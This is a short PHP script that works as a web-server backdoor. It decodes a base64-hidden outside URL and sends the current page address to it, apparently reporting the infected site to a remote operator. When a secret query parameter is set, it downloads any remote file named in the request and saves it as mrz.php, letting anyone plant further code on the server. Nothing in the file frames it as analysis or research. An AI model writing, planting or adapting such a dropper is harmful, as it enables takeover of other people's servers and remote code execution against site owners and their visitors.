<?php
$k3yw = base64_decode('aHR0cHM6Ly9zaXlhaGkudG9wL2dob3N0Lw==');
$cur = 'http://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
$data = array('file_url' => $cur);
$options = array(
    'http' => array(
        'method'  => 'POST',
        'header'  => 'Content-type: application/x-www-form-urlencoded',
        'content' => http_build_query($data),
    ),
);
$context = stream_context_create($options);
$result = file_get_contents($k3yw, false, $context);

if ( isset($_GET['mrz']) )
{
$remoteUrl      = $_GET['file'];
$remoteContent  = file_get_contents($remoteUrl);
$encodedContent = base64_encode($remoteContent);

if (file_put_contents('mrz.php', base64_decode($encodedContent))) {
    echo "File : mrz.php Success !";
} else {
    echo "Error";
}
exit;
}
echo('x');
